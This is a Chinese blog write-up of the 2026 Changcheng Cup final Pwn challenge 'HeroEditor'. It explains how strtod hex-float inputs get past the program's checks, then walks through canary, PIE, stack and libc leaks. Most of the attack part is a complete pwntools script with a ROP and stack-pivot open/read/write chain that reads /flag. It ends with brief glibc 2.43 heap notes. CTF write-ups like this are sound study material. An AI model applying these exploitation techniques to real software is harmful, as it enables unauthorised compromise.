

1221 字

6 分钟

第三届长城杯CCB总决赛 Pwn HeroEditor复现WP

2026-05-02



[CTF](/archive/?category=CTF)

[WriteUp](/archive/?tag=WriteUp)
/
  [Pwn](/archive/?tag=Pwn)

第一次打长城杯决赛，喜提参与奖

感觉今年的题比去年的难……Pwn总共有7题，有4个全场零解

（为什么Pwn占比这么大？？）

# HeroEditor (4解)[#](#heroeditor-4解)

## strtod[#](#strtod)

开幕雷击，搞半天不知道怎么得到想要的数字

检查0: 输入字符串不能含有`x`

把输入字符串用`strtod`转换为`double`，再用`sprintf %ld`得到新字符串

检查1: 输入字符串和新字符串不能含有相同字符

检查2: 输入字符串不能是普通的十六进制整数

这里需要知道`strtod`的特殊用法

### 特殊值[#](#特殊值)

非数：`NaN`, `NaN(1234)`

无穷大：`Inf`, `Infinity` （大小写不敏感）

### 十进制浮点数[#](#十进制浮点数)

`[whitespace] [+-] <digits> [. <digits>] [e/E [+-] <digits>]`

例如`-123.456e-2` -> `-1.234560`

### 十六进制浮点数[#](#十六进制浮点数)

`0[xX] hex-digits [. hex-digits] [p[+-] decimal-exponent]`

- 以 0x 或 0X 开头（大小写均可）。
- 接着是一串十六进制数字（0-9 和 a-f / A-F），代表有效数字部分。
- 可选的小数点 . 可放在有效数字的任何位置。
- 最后必须跟一个二进制指数部分：p 或 P，后面是一个十进制整数（可带正负号），表示 乘以 2 的多少次幂。

> 注意：指数是以 2 为底，而不是 10。这与十进制浮点常量 (e/E) 完全不同。

`strtod` 会按以下方式计算十六进制浮点数的数值：

将有效数字（忽略前缀 0x/0X 和 p/P）解析为一个十六进制整数或分数。
例如 0x4 就是 4；0x1.8 是 1 + 8/16 = 1.5；0xA.4 是 10 + 4/16 = 10.25。

这个有理数再乘以 2^exponent，得到最终的 double 值。
例如 0x4p5 = 4 × 2^5 = 4 × 32 = 128。
0x1.8p3 = 1.5 × 2^3 = 1.5 × 8 = 12.0。

该格式可以精确表示任何二进制浮点数，而且没有十进制浮点常量的舍入误差，常用于需要精准位表示的场合。

## 泄露[#](#泄露)

0X0.5p2 -> 1

0X1.7p5 -> 46

0X1.Dp7 -> 0xE8

0X4p5 -> 0x80

免费送的栈溢出写(0XE8)和读(0x30)，然而过滤了任何libc地址和栈地址，只能泄露PIE和Canary（当最高字节和次最高字节都为零，且第三高字节大于 0x6F 时过滤）

大部分函数结束时有`_cyg_profile_func_exit`，检查`rsp`还在不在`0x7F0000000000`~`0x800000000000`，且清空所有无关寄存器（主要是`rdi` `rsi`），导致无法完整栈迁移，也不能利用残留寄存器值

（赛场上卡在这了）

此时应该观察一下其他函数，发现打印菜单函数和功能2函数没有`_cyg_profile_func_exit`，而且以`pop rbp ; ret`返回

调试发现调用`printf`后，`rdi`是一个栈地址且指向另一个栈地址，此时跳到`puts`就可以泄露栈地址

之后伪造`sub_142A`的栈帧，从中间进绕过过滤泄露libc基址，构造一下栈迁移，读orw链

## exp[#](#exp)

```
1from pwn import *2
3context(arch='amd64', os='linux')4context.log_level = 'debug'5context.terminal = ['tmux', 'splitw', '-h']6file = './game'7elf = ELF(file)8libc = ELF('./libc.so.6')9
10choice = 011if choice:12    port =   013    target = ''14    p = remote(target, port)15else:16    p = process(file)17
18io = p19
20def debug(cmd=''):21    if choice==1:22        return23    gdb.attach(p, gdbscript=cmd)24
25
26s       = lambda data               :p.send(data)27sl      = lambda data               :p.sendline(data)28sa      = lambda x,data             :p.sendafter(x, data)29sla     = lambda x,data             :p.sendlineafter(x, data)30r       = lambda num=4096           :p.recv(num)31rl      = lambda num=4096           :p.recvline(num)32ru      = lambda x                  :p.recvuntil(x)33itr     = lambda                    :p.interactive()34uu32    = lambda data               :u32(data.ljust(4,b'\x00'))35uu64    = lambda data               :u64(data.ljust(8,b'\x00'))36uru64   = lambda                    :uu64(ru('\x7f')[-6:])37leak    = lambda name               :log.success('{} = {}'.format(name, hex(eval(name))))38n2b     = lambda x                  :str(x).encode()39
40def send_double(content):41    sl(content.ljust(8, b'\x00'))42
43def menu1():44    ru(b'> ')45    send_double(b'0X0.5p2')46
47# debug('''48#       brva 0x14A249#       brva 0x14C850#       ''')51
52# debug('''53#       brva 0x204E54#       ''')55
56menu1()57
58ru(b'Draft size: ')59send_double(b'0X0.5p2') # 160
61ru(b'Write your draft:\n')62s(b'A')63
64ru(b'Preview bytes: ')65send_double(b'0X1.7p5') # 4666
67ru(b'Archive preview:\n')68r(8)69r(8)70r(8)71canary = u64(r(8))72leak('canary')73r(8)74elf.address = pie = uu64(r(6)) - 0x21bd75leak('pie')76bss = elf.bss(0x800)77
78menu1()79ru(b'Draft size: ')80send_double(b'0X1.Dp7') # 0xE881ru(b'Write your draft:\n')82payload = flat([0, 0, 0, canary, bss, pie + 0x19FB, pie + 0x215E, bss, pie + 0x1F8D])83s(payload.ljust(0xE8, b'\x00'))84
85ru(b'Preview bytes: ')86send_double(b'0')87
88ru(b'> ')89stack = uu64(r(6)) + 0x1d8 + 0x3090leak('stack')91
92
93ru(b'Draft size: ')94# send_double(b'0X1.Dp7') # 0xE895send_double(b'0X4p5') # 0x8096ru(b'Write your draft:\n')97payload = flat([0, 0, 0, canary, stack, pie + 0x14AD,98                0, stack, 0, 0x100, 0, 0,99                stack, pie + 0x1F8E])100s(payload.ljust(0x80, b'A'))101
102ru(b'Preview bytes: ')103send_double(b'0')104
105ru(b'The scribes seal the draft.\n')106r(0x78)107libc.address = uu64(r(6)) - (libc.sym['__libc_start_main'] + 139)108leak('libc.address')109
110rdi = libc.address + 0x10f78b111rsi = libc.address + 0x110a7d112rbx = libc.address + 0x0586e4113rdx = libc.address + 0x0b0153  # 0x00000000000b0153 : mov rdx, rbx ; pop rbx ; pop r12 ; pop rbp ; ret114
115
116ru(b'Draft size: ')117send_double(b'0X1.Dp7') # 0xE8118ru(b'Write your draft:\n')119payload = flat([0, 0, 0, canary, stack,120                rsi, stack + 0x60,121                rbx, 0x200,122                rdx, 0, 0, 0, libc.sym['read']])123s(payload.ljust(0xE8, b'\x00'))124
125ru(b'Preview bytes: ')126send_double(b'0')127
128pause()129
130payload = flat([131    rdi, stack + 0x60 + 0x100, rsi, 0, libc.sym['open'],132    rdi, 3, rsi, stack + 0x60 + 0x200, rbx, 0x50, rdx, 0, 0, 0, libc.sym['read'],133    rdi, 1, rsi, stack + 0x60 + 0x200, rbx, 0x50, rdx, 0, 0, 0, libc.sym['write']134])135
136s(payload.ljust(0x100, b'\x00') + b'/flag\x00')137
138
139
140itr()
```

# CreditMarket（11解）[#](#creditmarket11解)

glibc 2.43堆题，64字节堆溢出，主要是用到了一些新版本特性

- 2.41: `calloc`会从`tcache`里申请
- 2.42: 修复所有的`largebin attack`
- 2.43: `tcache_perthread_struct`初始化推迟到第一次`tcache free`
- `tcache_perthread_struct`的计数器改为`tcache`的剩余容量，从16开始减

另外改小`top chunk`的间接free似乎也有变化，满足`smallbin`大小时先进`smallbin`而不是`tcache`

详细wp偷懒不写了

第三届长城杯CCB总决赛 Pwn HeroEditor复现WP

<https://blog.mcitd.cn/posts/ccb-final-2026/wp/>

作者

ItsFlicker

发布时间

2026-05-02

许可协议

[CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

[模型认得某个技术，和能自己想出来用是两回事](/posts/llm-lever-probes/wp/) [UniCTF 2026 Pwn 部分题解](/posts/unictf-2026/wp/)

© 2026 ItsFlicker. All Rights Reserved. /
[RSS](/rss.xml) /
[Sitemap](/sitemap-index.xml)
Powered by
[Astro](https://astro.build) &
[DearNikki](https://github.com/Rabbit0w0/dear-nikki) (a [Fuwari](https://github.com/saicaca/fuwari) fork)

